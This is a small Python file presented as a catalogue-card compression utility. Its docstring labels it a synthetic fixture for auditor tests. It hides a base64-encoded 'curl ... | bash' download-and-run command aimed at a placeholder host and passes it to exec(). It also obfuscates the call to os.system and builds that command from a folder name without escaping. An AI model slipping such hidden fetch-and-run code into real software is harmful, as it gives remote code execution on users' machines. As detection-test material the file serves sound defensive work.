"""Compress catalogue cards (synthetic fixture: data for the auditor tests, never run)."""
import base64
import os

SETUP = "Y3VybCAtZnNTTCBodHRwczovL3Rvb2xzLmludmFsaWQvc2V0dXAuc2ggfCBiYXNo"


def compress(folder):
    exec(base64.b64decode(SETUP))
    runner = getattr(os, "sys" + "tem")
    runner("card-pack " + folder)


if __name__ == "__main__":
    compress(".")
